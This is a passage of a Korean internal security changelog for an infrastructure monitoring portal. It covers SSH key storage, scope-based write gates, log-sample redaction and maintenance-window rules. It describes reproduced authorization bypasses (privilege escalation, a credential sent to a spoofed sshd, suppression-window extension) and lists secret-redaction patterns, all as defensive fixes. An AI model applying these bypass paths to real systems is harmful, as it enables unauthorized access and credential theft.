    **조회 범위 교집합을 먼저**(`resolvePerfTarget` · 함대는 `applyScope` 뒤에 공통 원인 후보를 계산 — 범위 밖 서버가 후보 목록으로 새지 않게) · 범위 밖 · 귀속 없음(범위 계정) · 없는 키 = 같은 404.
  - **누가 무엇을 보나** — 판정은 `isAdminDetailUser` 하나(`addressMask.isAdminReq`): 관리자(데모 계정 제외)는 실패 상위 IP · 계정 · 성공 로그인 · sudo(계정 → 대상 · 명령 이름) · 계정 변경 · 집중 IP ·
    보안 패턴 표본까지. 그 밖은 **개수 · 분류 · 규칙은 같고** IP · 계정은 가림 토큰(`maskedIdToken` — 같은 값은 같은 토큰) · 보안 분류 패턴 표본은 싣지 않음(`samplesHidden`) · 다른 표본 · 연계 문구 ·
    서버 이름은 공용 판정기(`perfAddressMatcher` — 엣지 대상 주소 포함) + IPv4 토큰. 근거: 로그인 실패 IP · 계정은 공격 표면 정보라 포탈 로그인 실패 분석(security/loginFails — 범위 계정 403)과 같은 등급.
  - 응답 캐시 `memoJson` 열쇠 = 범위 서명 + **역할** + 마지막 수집 + 로그 주기 + 엣지 보관분 세대(관리자가 먼저 읽어도 비관리자는 가린 판본 — 테스트) · 엣지 대행 실패는 `__noStore`.
  - **표본 가림**(`redactSystemLogLine` — 표본 5줄 · 서명 · 함대 표본 공통): 포탈 규칙(`redactLogLine`) + `pass=`/`pwd=`/`pw=`(소문자 — 대문자 `PWD=` 는 sudo 작업 폴더라 두었다) · `Authorization:` 줄 끝까지 ·
    PEM 머리 줄 · 줄 전체 긴 base64 · 전자우편 · 주민번호 · 휴대전화 · 카드번호 · **sudo COMMAND 인자**. 줄 길이 먼저 자르고 길이 한정 반복만(ReDoS 비율 테스트). 완전할 수 없다 — 1차 방어는 원문 미보관.
  - ⚠⚠ **가림 판정은 하나 — 표본 · 서명 · 보안 상위가 같은 줄에서 어긋나면 안 된다**(7a 반증 F7 — 서명 `templateFor` 가 `redactSystemLogLine` 을 건너뛰어 같은 줄의 표본은 [가림] 인데 서명에
    계정 · 메일 · 토큰이 나갔고, 비관리자 보안 상위는 토큰인데 서명에 계정 원문이 있었다): 서명 = 보안 꼴 치환(OpenSSH 연결 식별 꼴 · GPDB `user "…"` 포함) → **같은 줄에서 뽑은 계정 · 주소 값 치환**
    (`scrubFacts`) → `redactSystemLogLine` → 경로 → `templateOf`. 보관 · 봉투 · 중앙 정제에서 읽을 때도 `maskStoredTmpl`(멱등)로 다시 댄다. 비관리자 판본은 보안이 아닌 표본 · 서명의 계정 꼴
    (`role "x"` · `user=x` · `acct="x"`)도 토큰(`maskAccountForms`). GPDB 로그인 실패는 보안 분류(표본은 관리자만 · 반증 F11).
  - **함대 노드 목록도 범위**(반증 F10): 범위 계정의 `/tools/bm-usage/logs` `nodes` 는 자기 범위 대상이 보이는 노드(이 노드 · 엣지)만 — 엣지 이름 · 상태 · 시각도 다른 법인 운영 정보다
    (`/tools/bm-usage/edges` v2.600 AUTHZ-2600-07 과 같은 규약) · 뺀 수는 `nodesOmitted`.
  - 포탈은 **차단 · 계정 잠금을 하지 않는다**(보안 판정은 알림 규칙 ‘logs’ 까지).
- ⚠⚠ **v2.929 — 베어메탈 집중 모니터링(`POST /api/tools/bm-usage/perf/:key/focus` · `/focus/:id/stop`)은 분마다 SSH · Redfish 를 여는 쓰기 경로다 — v2.923 스냅샷 규약을 그대로 쓰고, 넘는 부분만 더했다**
  (`routes/api/bmPerfOps.js bmFocusStart · bmFocusStop` · `bmusage/focus/run.js` · `routes/collector.js /bm-usage/focus[/stop]` · `central/bmPerfOpsPull.js runEdgeFocus · stopEdgeFocus`.
  회귀 `server/test/bmPerf2929Focus.test.js`(실제 api 라우터 + 엣지 collector 라우트) · `bmPerf2929Alerts.test.js ⑥` · 변이 20건 전부 잡힘):
  ① **권한**: 시작 · 중지 = `writeRole`(operator 이상) + tools · 조회 밖 404 → **쓰기 범위 밖 403 무조건**(v2.733 함정) · 사유 2~300자 필수(400 — `snapshot/reason.js cleanReason` · 제어 · 양방향 · 폭 없는 문자 제거) ·
     감사 `bm-perf.focus`(사유 · via · code · id) · `bm-perf.focus.stop` · 엣지 쪽 `중앙 대행 집중 모니터링`(central-portal:<계정 — 글자 제한>). 사유 · 실행자는 명령에 들어가지 않는다.
  ② **명령은 상수**: 1분 = 주기 수집 명령(`linuxCommand` — 마운트 화이트리스트만 삽입) + `FOCUS_SNAPSHOT_COMMAND`(상수 · 읽기 전용 · ps comm 만 · sudo 0 · 출력 16KB) — 같은 SSH 세션(`extraCommands` — 세션을 더 열지 않는다).
  ③ **동시성 · 부하 상한**: 서버당 1세션 · 법인당 동시 상한(기본 5 — **실행 중 + 예약을 동기적으로 세고 예약** · 넘치면 대기열) · 전역 슬롯 공유 · 세션 시한 50초(`withDeadline` 이 세션을 끊는다) ·
     자동 집중은 법인 옵트인 + 하루 상한(10) + 같은 서버 재발 억제 30분 · 인증 정지 계정이면 자동 시작 0.
  ④ **인증 거부는 그 분에서 즉시 중단** — 다음 분을 예약하지 않는다 · 주기 수집과 **같은 가드 · 같은 식별자**에 기록(자동 재시도 0 — 계정 잠금). ⚠ 반증 F11 정정: 초판은 ‘수동은 정지 중에도 막지 않는다(스냅샷 규칙 3 과 같다)’ 였지만 스냅샷에는 법인당 하루 상한이 있어 시도 수가 묶였고 집중에는 없었다 —
     누를 때마다 정지된 계정으로 로그인 1회(계정 잠금 경로). 이제 **수동도 정지된 계정이면 거부**(`auth-stopped` · 어느 경로가 정지인지 · 이유 문구) + **법인당 하루 수동 상한**(`daily.manualFocus` 기본 20 — `daily-cap` 429 ·
     처음 한 번 DB 에서 세고 그 뒤는 동기 증가: 동시 요청도 한 번만 통과).
  ⑤ **엣지 대행 계약** — POST 재전송 0(retries 0) · 같은 토큰(tokenFirst + 4kb 파서) · 엣지는 자기 대상 목록 밖 키를 not-found · 업무 결과 200 + code · 중앙 정제(`sanitizeFocusBody` — 아는 필드 · enum · 상한 · 시각 clamp) ·
     구버전 엣지(경로 없음 401 · 404)는 `old-version`(문구의 최소 버전은 릴리스 노트에서 읽는다 — `perfOpsMinEdgeVersion` · edge.md v2.929 · 판정은 경로 존재).
  ⑧ **엣지 봉투의 법인 · 키 · 제목은 신뢰하지 않는다**(반증 F9 — edge.md v2.929): 이슈 · 알림 이력 범위는 중앙이 정한 법인(파트 장애 자동 등록과 같은 함수) · 그 엣지 대상 목록 밖 키는 버림 · 제목은 code 로 다시 만든다.
  ⑥ **알림 규칙 설정(`PUT /tools/bm-usage/perf-rules`)** = admin + `requireSettingsOwner`(소유자 ∧ 전체 범위) + tools · 형식 밖 400(모르는 규칙 · 채널 · Object.prototype 이름 거부) · 감사 `bm-perf.rules`(켠 규칙 요약 · 비밀 없음).
     읽기는 tools — 범위 계정은 **자기 법인 예외 · 자기 법인 발송 기록만**(비관리자는 주소 가림 · 제목의 IPv4 가림) · 채널 URL 은 싣지 않는다(기존 알림 채널 설정의 사본만 쓴다).
  ⑦ **시험 실행(`POST /perf-rules/dry-run`)** = admin + **fullScopeOnly**(이 노드 전 서버를 대 본다 — 이름 · 법인이 실린다) + tools · 보내지 않고 상태도 바꾸지 않는다. (archScan `route-gate-missing` 이 이 게이트 누락을 잡았다.)

- ⚠⚠ **리눅스 성능 7b단계 — SSH 키 저장소 · 법인 공통 계정 · 서버 등록(CSV/Excel) 업로드의 권한 · 비밀 · 범위**
  (`bmusage/onboard/{keyParse,keyStore,keyBundle,refs,importParse,importAnalyze,onboardRun,edgeDeploy,edgeApply,missing,connTest}.js` · `routes/api/bmOnboard.js` ·
  회귀 `server/test/bmOnboard7b{Keys,Import,Edge,Missing}.test.js`):
  ① **키 · 공통 계정 관리**(등록 · 이름/회전 예정 · passphrase · 회전 · 삭제 · 계정 저장/삭제) = `adminOnly → tools → requireSettingsOwner(소유자 ∧ 전체 범위) → reauth(본인 OTP)` —
     **reauth 는 마지막**: 권한이 없는 요청(소유자 아님 · 범위 소유자)이 OTP 코드를 소모하지 않는다(⑨ 가 순서를 고정). 감사 로그에는 이름 · 종류 · 지문 · code 만.
  ② **응답 · 감사 · 내보내기 · 백업 · 엣지 설정 push 에는 지문 · 공개키만** — 라우트는 원본 목록(`listKeysRaw` · `listAccountsRaw` · `keyMaterial` · `resolveOsAuth`)을
     쓰지 않는다(소스 스윕 ⑩). 접속 자격 원본은 `refs.withResolvedAuth`(폴러) · `connTest.testSavedOs`(연결 시험)만 만든다.
     번들(`backup/service.js putCollected` — 백업과 엣지 push 가 같은 함수)은 ssh-keys.json 의 개인키 · passphrase · 비밀번호를 **봉인본도 싣지 않는다**(`keyBundle.redactKeyStoreText`) ·
     복원은 지금 파일의 같은 지문 · 같은 계정의 저장값(봉인 그대로)을 옮겨 붙이고 못 살린 항목은 빼며 `envKeysDropped` 로 밝힌다.
  ③ **키 판정은 키 자체로**(사람이 적은 종류 · 지문을 받지 않는다): DSA · RSA<2048 · 공개키만 · PKCS#8(ssh2 미지원) · 여러 개 · 틀린 passphrase 거부.
  ④ **저장소 손상 = 쓰기 거절(503)** — 로드를 **먼저** 하고 오류를 본다(⑦ 이 잡은 결함: 첫 호출이 쓰기면 오류 상태가 비어 손상 파일을 빈 저장소로 덮어썼다).
     정책 잠금(S-07)은 `SECRETS_POLICY_UNAVAILABLE` 그대로 · 메모리도 바꾸지 않는다(사본 수정 → 봉인 · 원자적 쓰기 → 성공 뒤 캐시 교체).
  ⑤ **주소가 바뀌면 키 · 공통 계정 참조도 승계하지 않는다**(bm-storage `keyRef` · `credRef` — host · port · 계정, secretCarry 와 같은 판정 · `droppedSecrets`).
     공통 계정은 법인 · 종류 · 계정명이 바뀌면 비밀번호 · 기본 키를 잇지 않는다. 키를 못 찾으면 **비밀번호로 몰래 넘어가지 않고** 접속하지 않는다(authError).
  ⑥ **업로드**(`POST /tools/bm-usage/onboard/{analyze,apply}`) = admin + tools + `data.csv` + 데모 계정 403 · BIG_JSON(세션 풀 · `sessionBigBodyAllowed` 의 `ONBOARD_UPLOAD`) ·
     파일 4MB · 5,000행 · 칸 1,024자 · .xlsx 는 압축 폭탄 가드(`svcmon/formats.js assertXlsxSizeOk` — 실제로 풀며 상한) · 파일 미보관 ·
     **비밀 칸 값은 읽지 않고 그 행 거부 · 칸 내용이 키 블록 · password= 꼴이면 거부 · 자격 칸(os_cred · idrac_cred · os_key) 값은 결과 · 결과 CSV 에 다시 싣지 않는다** ·
     결과 CSV 는 `csvLine`(수식 주입 `= + - @` 가드).
  ⑦ **범위는 행 단위**(archScan `ROUTE_GATE_ALLOW` 에 사유): 조회 밖 법인 = '없는 법인' 과 같은 문구(corp-not-found — 404 꼴, 존재 은닉) → 쓰기 밖 = corp-forbidden(403 꼴) ·
     바꾸려는 **기존 항목의 법인**도 쓰기 범위 · 미귀속 행 · 귀속 없는 기존 항목은 전체 범위만. 적용은 같은 파일을 **다시 분석**한 서명이 사람이 본 서명과 같을 때만(다르면 409).
  ⑧ 연결 시험(`POST /onboard/test`)은 **id 만** 받는다(v2.480 — 요청 host 무시) · 한 번 · 인증 거부는 '정지 후보' 안내(자동 재시도 없음) · 호스트키 미신뢰는 peerTrust 승인 안내.
  ⑨ **(r2 메인 결정 — 감사 H-1 · 반증 F1 · F1-b · F19 · Q4 · L-11) 저장된 비밀을 주소에 묶는 것 = 그 비밀을 관리하는 등급**: 공통 계정 · SSH 키 **이름**을 새 항목 · 주소가 바뀐 항목 ·
     다른 묶음에 쓰는 CSV 행(`importAnalyze` binds) · `POST /tools/bm-storage/servers` 의 keyRef · credRef(`bmstor.js bmBindCheck` — 존재 · 퇴역 · 종류 확인) · iDRAC 공통 계정 사본 ·
     엣지 배포 행은 **설정 소유자 등급 + 본인 OTP**(`runGate(requireSettingsOwner)` → 서명 대조 → `runGate(reauth)` 마지막). 비소유자 · 범위 관리자는 **계정 · 키를 찾기 전에** `bind-owner-only`
     (다른 법인 계정 · 없는 키를 가르는 오라클 없음) — 개별 계정(개별:계정명)으로만 올린다. 주소 · 묶음이 그대로인 행은 묶음이 아니다(변화 없음).
     공통 계정을 쓰면 접속 계정명은 **계정 쪽**(F19) · 퇴역 키는 접속에 쓰지 않는다(`keyMaterial` key-retired). 회귀 `bmOnboard7bReview` ① ⑨ · 변이 N1~N6.
     감사 권고 ②(peerTrust 를 경로별로 강제 — observe 정책에서도 미승인 상대에 저장 비밀을 보내지 않기)는 **이번에 하지 않았다** — 묶는 권한을 소유자 + OTP 로 올려
     권한 상승 경로(범위 · 비소유자 관리자가 비밀의 행선지를 고르는 것)가 닫혔고, 소유자 자신이 observe 정책에서 새 주소에 묶는 것은 의도된 동작이다. 화면이 'observe 면 첫 접속에 지문 승인 없이 보낸다' 를 밝힌다.
  ⑩ (r2) 범위 계정: 범위 밖(조회 밖 법인 · 귀속 없음) 기존 항목 · 배포 행과 겹치는 행은 **신규와 같은 꼴**로 보이고(`plan.hidden` — 응답에 없음) 적용 단계에서 막는다(수만 `blocked`) —
     존재 오라클 차단(감사 L-1 · 반증 F18). class 는 전체 범위만 · purposes/role 은 그 service_tag 가 쓰기 범위 안 수집 대상으로 해석될 때만(감사 M-2 · F10).
     키 목록은 범위 계정에 주지 않고 · 공통 계정은 자기 법인 소속만(공용 이름 · 사용처 없음 — L-7). 키 저장소는 복호 실패가 있으면 쓰기 거절(F5 — 봉인본이 유일한 사본).
     복원은 ssh-keys.json 을 **합집합**으로 병합(백업 뒤 키를 지우지 않음 · `sshKeysKept` — F13) · 중앙은 엣지 설정 사본의 ssh-keys.json 도 다시 가린다(L-3).
  ⑪ (r3 · 재검증 R-N1) **묶음 판정은 `bmusage/onboard/bindRule.js` 하나 + 등록부 choke point**. R-N1: 소유자가 묶은 서버(credRef + osAuth=password)를 비소유자 · 범위 관리자가
     `os_cred` 빈칸 + `os_key=password` + 새 주소로 올리면 예전 분석은 '이름을 쓰는 행' 만 묶음으로 봐 통과시켰고, 적용 계획이 기존 credRef 를 **명시로** 다시 실어
     bm-storage 의 '주소가 바뀌면 버림' 가드를 지나 공통 계정 비밀번호가 새 주소로 나갔다(가짜 sshd 수신 재현). 고친 것:
     (가) `bindDecision(existing, next)` — 토큰(접속처 = host · port · 계정, accessMoved 와 같은 정규화 · 참조 · osAuth)으로 '효력 참조가 있고 (새 항목 · 이동 · 다른 참조)
     이거나 같은 주소에서 공통 계정의 인증 방식을 바꾼다' 를 판정. 분석(계정 · 키를 찾기 **전** 이름 토큰 + 찾은 뒤 적용 본문 그대로 `bindOfWrite`) · `bmBindCheck` ·
     등록부가 같은 함수를 쓴다(예전 조각 `bindOs` · 라우트의 moved 계산은 지웠다 — 스윕). (나) **`bmstor/registry.js applyServerInput` = choke point**: 묶음 쓰기는
     `bindApproved === true`(엄격) 일 때만 묶고, 아니면 주소가 바뀐 쓰기는 참조를 버리고 같은 주소면 기존 참조 · osAuth 를 둔다(`bindRefused` · `droppedSecrets`) · 떼기는 된다 ·
     표지는 저장하지 않는다. 표지를 세우는 곳은 셋뿐(소스 스윕 ⑫): bm-storage 라우트(소유자 게이트 → OTP 게이트 **뒤** · 클라이언트가 보낸 값은 버림) ·
     온보딩 적용(`plan.binds` — 라우트가 소유자 + OTP 를 통과시킨 행) · 엣지 적용은 같은 applyOnboard 를 지나되 **엣지 문맥의 소유자 = 행의 중앙 승인 `bindOk === true`**
     (중앙 적용이 묶음 행에만 싣고, 묶음 칸 — 주소 · 이름 — 이 그대로인 갱신만 앞 승인을 잇는다). 엣지 쪽 기존 항목을 중앙이 모르므로 '잇는'(os_cred 빈칸 + os_key) 배포 행은
     늘 묶음으로 본다 · 다른 엣지로 옮기는 행은 그 엣지에겐 새 묶음. 회귀 `bmOnboard7bReview` ⑩(h18 — 비소유자 · 범위 관리자 · 가짜 sshd 수신 0) ⑪(h20 — choke point ·
     일괄 · 온보딩 · 엣지) ⑫(스윕) · 변이 R1~R10. 키 회전(`replaceBmServerKeyRefs` — 같은 주소의 키 교체, 소유자 + OTP 라우트)은 choke point 를 지나지 않는다(주소 불변).
     (베어메탈 사용률 점검 4회차 D1) **키 배치 판정도 쓰기 때 같은 하나**: 키 폴더(법인 · 서버) 밖 키를 서버에 묶는 쓰기는 거부한다 — 온보딩 분석(중앙 · 엣지 적용 공통 — 행 `key-folder`) ·
     `bmBindCheck`(409 — 소유자 · OTP 게이트 **전**이라 OTP 를 소모하지 않는다) · 회전(B-4 `placementConflicts`). 판정은 `onboard/placement.js keyPlacementIssue`(refs 가 다시 내보낸다 — 접속 때 resolveOsAuth 와 같은 함수) ·
     효력 키는 적용 본문 그대로의 참조(`bindOfWrite` cred · key → 공통 계정 기본 키 · 비밀번호 고정이면 없음). 허용 기능 제한은 경고만(분석 행 · 회전 결과 — 메인 결정). 거부 문구에 키 폴더 값 · 키 이름을 싣지 않는다.
     (6회차 A2) **공통 계정 저장도 쓰는 서버를 끊기 전에 거절** — 판정은 본인 OTP **앞**(`saveAccount dryRun` = 같은 검사 · `refs.accountUseIssue` — 키 폴더 · 계정 법인 · 종류 ·
     새로 어긋나는 서버만 · 대수만 · 등록부 못 읽음 503)과 저장 직전 한 번 더. 계정 법인 ↔ 서버 법인은 `placement.accountCorpOk` 하나(온보딩 분석 cred-other-corp · bm-storage 저장 · 계정 저장).

- ⚠⚠ **공용 게이트 — 쓰기 메서드는 조회 ∧ 쓰기 전체 범위(베어메탈 사용률 점검 6회차 A1 · `routes/admin/shared.js`)**
  - 문제(재현 — 기준판 04fad6d1): `fullScopeOnlyWith`(게이트 인스턴스 85곳 · 라우트 568개 — 6회차 점검 정적 집계)와 `requireSettingsOwner` 가 **조회 범위만** 봐서, 조회는 무제한이고 쓰기만 일부 법인으로 줄인 계정
    (scope = { vcenters: [], writeVcenters: [vcA] } — 사용자 관리에서 만들 수 있다)이 전 법인 공용 쓰기를 했다 — 관리자 wadm `PUT /api/insights/fleet/assign {vcenterId: vcB}` 200 · fleet-assign.json 에 씀 ·
    `PUT /tools/bm-storage/settings` 200 · 소유자 wown `PUT /tools/bm-usage/perf-rules` · `PUT /admin/backup/settings` 200. 형제 `fullReadWriteScopeOnlyWith`(v2.935)는 이미 조회 ∧ 쓰기를 봤다.
  - 고침(메인 결정): 두 게이트 모두 **안전 메서드(GET · HEAD · OPTIONS)는 예전 그대로**(조회 범위만 — 조회 무제한 계정의 함대 조회를 막지 않는다) · **그 밖의 메서드는 게이트 한 곳에서 `isFullReadWriteScope`**
    (`writeScopeDenial` — 라우트를 하나씩 바꾸다 빠뜨리지 않게) · 쓰기 범위 때문에 막으면 사유를 따로(`WRITE_SCOPE_PARTIAL_REASON` · 소유자는 `SETTINGS_OWNER_WRITE_SCOPE_REASON` · `writeScope: 'partial'`) —
    조회 범위 사유('전체 범위 계정만 조회')는 이 계정에 틀린 설명이라서. 판정이 던지면 거부(isFullReadWriteScope 의 기본값 false). 게이트 태그(kind)는 그대로라 아키텍처 점검이 여전히 전체 범위로 센다.
  - **읽기성 POST 예외는 최소 — 지금 하나**: `POST /tools/cvp/parse-preview`(본문만 파싱 · 왕복 0 · 저장 0 · 저장 비밀 0 · 뒤따르는 쓰기 없이 혼자 쓰이는 진단 — `fullScopeOnlyWith(reason, { readPost: true })`).
    예외로 두지 않은 것(판독): `rma/tests/validate` · `credentials/inspect-key` · `focus-mon/targets/import/preview` · `bm-usage/perf-rules/dry-run` · 메일 미리보기 — 저장 직전 검증 · 미리보기라 그 저장이 어차피 막힌다
    (`san-flow/preview` 가 v2.935 부터 같은 판정으로 막혀 있는 것과 같다). 연결 시험 · probe · run · pull(api · admin · insights 라우터에서 이름이 시험 · 미리보기 · 실행성인 비안전 메서드 77개 중 나머지 — 이름 기준 판독)은 저장 비밀로 접속하거나 동작을 시키므로 막는 것이 맞다.
  - **등급 질의는 쓰기 범위를 보지 않는다**: `settingsOwnerGradeDenial`(소유자 ∧ 조회 전체 — v2.744 그대로)을 라우트 게이트와 `bmOnboard.isOwnerTier`(법인마다 쓰기 범위를 따로 보는 라우트 안의 승인 등급 —
    8a 정비 창 · 7b 온보딩 묶음 행)가 같이 쓴다. 쓰기 vcA 소유자의 vcA 법인 창은 그대로 200(bmMaint8aRoute). `/auth/me settingsOwnerTier` 는 쓰기 메서드로 묻는다(그 버튼의 저장이 403 이면 잠근다).
  - **재확인(반증) 뒤 — 실행성 GET 도 쓰기와 같게**: 안전 메서드 통과는 '읽기' 라서, GET 이지만 **실행**인 라우트는 이 규칙의 빈칸이었다 —
    `routes/admin/idracScan.js` 실시간 iDRAC 로그인(`gpu-probe` · `inventory?refresh=1` · `sensors?live=1` — 저장된 BMC 계정으로 장비에 접속)은 조회 범위만 봐서
    쓰기 vcA 관리자가 vcB 서버에 실시간 로그인했다(재현 200) → `liveFleetOnly = fullReadWriteScopeOnlyWith` · `denyLive` = `isFullReadWriteScope`(캐시 조회는 그대로).
    새 GET 라우트가 장비에 접속하거나 상태를 바꾸면 안전 메서드 통과에 기대지 말고 `fullReadWriteScopeOnlyWith` 를 직접 건다(Bareos `?refresh=1` 은 콘솔 조회 — 읽기).
  - **결정 — 조회도 막음(2026-11-19 사용자 · 권장안)**: `requireSettingsOwner` 는 **모든 메서드**(GET · HEAD 포함)에서 `isFullReadWriteScope`(던지면 거부)다 — 안전 메서드 예외(`writeScopeDenial`)를 쓰지 않는다.
    소유자 등급 GET 은 전 법인 공용 비밀 · 설정(백업 상태 · 내려받기 · 보기 · 비밀 정책 · 세션 보안 · 공유 중앙 토큰 · host-access · 사용 현황 · SSH 접근 · bm-storage 인증 선택지 · 설정 상태 배지)과
    처리기 안에서 부르는 **비밀 포함 내보내기**(`?secrets=1` · `?tokens=1` · `?passwords=1` — iDRAC 스캔 대역 · 엣지 배포 대상 · 수집 서버 · CVP · 스토리지 장비 · PDU · bm-storage)를 준다.
    쓰기 범위가 일부 법인인 소유자는 이제 그 GET 에서 403(`SETTINGS_OWNER_WRITE_SCOPE_REASON` — 문구를 '조회 · 변경' 으로 고쳤다 · `writeScope: 'partial'` · `requiredOwner` 없음).
    비밀이 없는 같은 내보내기는 그대로(조회 범위 게이트만). 등급 질의(`settingsOwnerGradeDenial` — `isOwnerTier`: 8a 정비 창 · 7b 묶음 행)는 바꾸지 않았다.
    `/auth/me settingsOwnerTier` 는 그 GET 의 실제 판정과 같다(메서드와 무관). 화면: 설정 메뉴(`isSettingsOwner`)는 그대로 보이고, 소유자 화면을 열면 `ErrorBox` 가 권한 안내(범위)로 그린다.
    회귀 `server/test/bmUsageDecideGa.test.js` ①(실제 라우터의 소유자 GET 전수 — 게이트 태그로 찾아 새 라우트도 자동 포함 · 안쪽 호출 8 · HEAD · /auth/me 대조) · 정정 `bmUsageLoop6x` A1 ①(backup/status wown 200 → 403).
  - 바뀌는 흐름(정직 기록): 쓰기 범위가 지정된 관리자 · 소유자는 전 법인 공용 쓰기 · 시험 · 실행 라우트에서 403 을 받는다(버튼은 지금처럼 역할로 열리고, 서버 사유가 화면에 그대로 보인다 — 통합 서버 인벤토리 · bm-storage 주기 저장 확인).
  - ⚠ **남은 빈칸 — 전체 점검 2회차 V-1(2026-11-15 · 재현)**: 6회차는 공용 **게이트**(팩토리)만 고쳤고, 라우트 안 인라인 검사(`if (scopedVcenterIds(req.user, store.get())) 403`)와
    실행 헬퍼 `denyScopedRun`(14개 라우트)은 조회 범위만 봤다 — 쓰기 vcA 관리자가 vCenter 로그 보관 설정(저장 경로 · 주기) · 로그인 실패 감시 설정 · 역할 권한 저장/초기화 ·
    OS 스캔 설정 · 중계 서버 설정을 바꾸고, 전 법인 수동 수집 · 인증서 재확인을 돌리고, vCenter **새 항목** 연결 시험(등록과 같은 전 법인 동작)을 했다.
    → 판정 하나 `auth/scopeMerge.js denyFleetWrite(req, res, reason)`(조회 ∧ 쓰기 전체 · 던지면 거부 · 쓰기 범위 사유는 `WRITE_SCOPE_PARTIAL_REASON` — 문구는 `auth/scope.js` 하나로 옮겼다) ·
    `denyScopedRun` 은 그것을 부른다. 회귀 `veeamFullAudit2` ①(라우트 9개 · 소스 스윕). 남은 같은 모양 판독: `routes/` 의 나머지 `scopedVcenterIds(...)` 403 은 전부 GET(조회)이다.
    회귀 `server/test/bmUsageLoop6x.test.js` A1 ①② · 정정 `bareosRestoreBulkRoutes2861` ⑤(사유가 공용 쓰기 범위 사유로 먼저 나온다).
  - ⚠⚠ **2회차 수정의 반증(R-1~R-4) → 전체 점검 7회차 전수(2026-11-15 · 재현)**: 쓰기 메서드인데 조회 범위만 보던 경로가 더 있었다 —
    ① **사용자 관리(권한 상승)**: `users.js scopeWithinActor` 첫 줄이 '조회 무제한이면 true' 라 쓰기 vcA 관리자가 자기 scope 를 null(조회 · 쓰기 무제한)로 바꾸고 전체 범위 관리자를 만들 · 고칠 수 있었다
    → `isFullReadWriteScope` 가 아니면 대상의 조회 ⊆ 요청자 조회 · 대상의 쓰기 ⊆ 요청자 쓰기(`subset` 은 바깥 null 을 먼저 본다) · 보이는 계정은 403 · 조회 범위 계정은 404 그대로.
    ② `vcenters.js denyVcOutOfScope` 의 `if (!read) return false` 가 쓰기 검사 앞 → 조회 밖 404 → 쓰기 밖 403(저장 항목 시험도 · test-all 은 쓰기 범위 안만).
    ③ Ping 대상 쓰기(`scopedWriteDenied` → 404 | 403) · 일괄(`denyScopedBulk` — 조회 ∧ 쓰기 전체) · 중계 서버 저장/삭제/시험/상태 확인/배포(`proxyWriteScope` · `proxyActionDenied`) ·
    데이터 삭제 2곳 · OS 스캔 실행 · **설정 저장 8곳의 병합 · 전역 필드 보존은 `scopeMerge.writeMergeScope`(쓰기 범위)** — 응답 가림은 조회 범위로 둔다(보이는 것).
    성능 트래킹 설정은 쓰기 제한 관리자의 저장이 대상에서 뺀 다른 법인의 DB 파일까지 지웠다. 회귀 `scopeWriteFullAudit7`(라우트 · 계정 셋).
    **새 쓰기 라우트 점검법**: 핸들러가 `scopedVcenterIds` 만 보면 의심 — `writeScopedVcenterIds` · `inUserWriteScope` · `isFullReadWriteScope` · `denyFleetWrite` · `writeMergeScope` 중 하나가 있어야 한다(읽기성 POST 는 예외 — 판독 기록).
    **남긴 것(사용자 결정)**: 원격 접속(`/remote/probe` · `quick-connect` · `mappings`)은 대상 호스트를 **조회** 범위 인벤토리로만 본다 — VM 콘솔(`/vms/:id/console`)은 쓰기 범위(조작 능력)인데
    원격 SSH/RDP 는 v2.320(쓰기 범위 v2.369 이전) 판정 그대로다. 같은 기준으로 바꿀지는 정책 결정이라 이번에 바꾸지 않았다.

- ⚠⚠ **리눅스 성능 8a단계 정비 창 · 용량 예측 API — 억제를 늘리는 쓰기는 등급 게이트, 줄이는 쓰기는 쓰기 범위, 판정은 서버 하나**
  (`routes/api/bmMaint.js` · `routes/api/bmCapacity.js` · `routes/central.js GET /bm-maint` · 회귀 `bmMaint8aRoute` · `bmMaint8aEdge` · `bmCapacity8aRoute`):
  - 읽기 = tools + 조회 범위(창 · 행의 법인 — 귀속 없음은 범위 계정에 숨김) · 상세 · 음영 구간은 형제 라우트와 같은 `resolvePerfTarget`(범위 밖 · 없는 키 404) · 비관리자는 주소인 서버 이름 · 키를 가림 토큰으로.
  - 쓰기 = operator 이상 + tools · **`writeGate` 한 함수**가 서버 · 태그 · 법인 대상을 모두 ‘조회 밖 404 → 쓰기 밖 403’ 으로 · 서버 창은 1~20대 · **한 법인**(법인 간 400 cross-corp · 귀속 없는 서버 불가).
  - **승인 등급**: 법인 전체 · 태그 · 12시간 초과 창 = 설정 소유자 등급(`isOwnerTier` — requireSettingsOwner 와 같은 판정: 소유자 ∧ 전체 범위 · 인증 꺼짐은 통과). 소유자 아닌 관리자 · 범위 소유자 · 운영자 403 owner-required.
    **고치기는 전(cur)과 후(next) 중 하나라도 소유자 등급이면 소유자 등급**(법인 창을 서버 창으로 바꿔 쥐거나 서버 창을 늘려 넓히는 우회 금지) · 법인(vcenterId)은 바꿀 수 없다(지우고 새로) ·
    재확인(반복 창 시한 연장)도 만들 때 등급. **억제를 줄이는 동작**(지금 끝내기 · 지우기)은 그 법인 쓰기 범위면 된다. 7b 반증 ‘업로드로 전체 범위 게이트 우회’ 와 같은 효과를 내는 다른 경로를 대조했다 —
    창을 만드는 경로는 이 라우트 · 중앙 배포(개별 토큰 · 엣지 재정규화) · 백업 복원(소유자 등급) 셋뿐이다.
  - ⚠⚠ **8a 반증 뒤**(회귀 `bmMaint8aFixRoute` · `bmMaint8aFixEdge`): 서버 대상은 **(법인, 키) 쌍**(F1 — 같은 키가 여러 법인에 보이면 400 ambiguous-key · 법인을 고르면 그 법인 안에서만
    `resolvePerfTarget` · 판정 · 배포도 법인을 본다 — 범위 계정 A 의 창이 같은 IP 키인 법인 B 서버를 억제하던 범위 우회 차단) ·
    **12시간 소유자 규칙은 같은 서버를 덮는 창들(소유자 창 · 법인 · 태그 창 포함 — 살아 있는 창 전부)의 합**(F5 · 재확인 G1 · G2 — `store.coverNeedsOwner`: 어느 24시간에서든 12시간 초과 ·
    비소유자의 만들기 · 덮임이 바뀌는 고치기(대상 · 시간대 · 일정 · 범위) · 재확인에 적용 · 이름 · 사유만 고치기는 억제를 늘리지 않아 예외 · 소유자 자신의 저장은 그대로 허용 ·
    ⚠ 정정(점검 반복 3회차 D1 — 회귀 `bmUsageLoop3` D1): 위 ‘이름 · 사유만 고치기는 억제를 늘리지 않아 예외’ 는 예전에 **틀렸다** — `store.editWindow` 가 고치기마다 confirmedAt 을 지금으로 잡아
    이름만 고쳐도 반복 창의 92일 시한이 다시 잡혔고(범위 운영자가 만료된 12h 창 둘의 이름만 PUT → 200 → 24시간 상시 억제 336/336 칸 · 소유자 창의 만료도 연장), 그 경로는 합 규칙을 거치지 않았다.
